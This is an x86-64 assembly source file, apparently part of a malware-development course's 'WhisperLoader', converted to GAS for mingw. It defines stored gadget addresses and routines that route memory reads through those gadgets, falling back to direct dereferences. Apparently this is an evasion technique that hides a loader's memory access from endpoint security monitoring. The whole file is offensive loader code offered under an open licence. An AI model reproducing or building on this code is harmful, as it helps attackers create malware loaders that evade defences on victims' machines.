# Copyright 2026 MalDev Academy (converted from MASM to GAS for mingw)
# WhisperLoader - Licensed under the Apache License, Version 2.0

    .data
    .globl g_qGadgetQwordAddress
    .align 8
g_qGadgetQwordAddress:
    .quad 0

    .globl g_qGadgetDwordAddress
    .align 8
g_qGadgetDwordAddress:
    .quad 0

    .globl g_qGadgetWordAddress
    .align 8
g_qGadgetWordAddress:
    .quad 0

    .text
    .globl SetGadget
SetGadget:
    movq %rcx, g_qGadgetQwordAddress(%rip)
    movq %rdx, g_qGadgetDwordAddress(%rip)
    movq %r8,  g_qGadgetWordAddress(%rip)
    ret

    .globl ReadQwordViaGadget
ReadQwordViaGadget:
    movq g_qGadgetQwordAddress(%rip), %rdx
    testq %rdx, %rdx
    jz 1f
    movq %rcx, %rax
    jmp *%rdx
1:
    movq (%rcx), %rax
    ret

    .globl ReadDwordViaGadget
ReadDwordViaGadget:
    movq g_qGadgetDwordAddress(%rip), %rdx
    testq %rdx, %rdx
    jz 1f
    movq %rcx, %rax
    jmp *%rdx
1:
    jmp ReadQwordViaGadget

    .globl ReadWordViaGadget
ReadWordViaGadget:
    movq g_qGadgetWordAddress(%rip), %rdx
    testq %rdx, %rdx
    jz 1f
    movq %rcx, %rax
    jmp *%rdx
1:
    jmp ReadDwordViaGadget
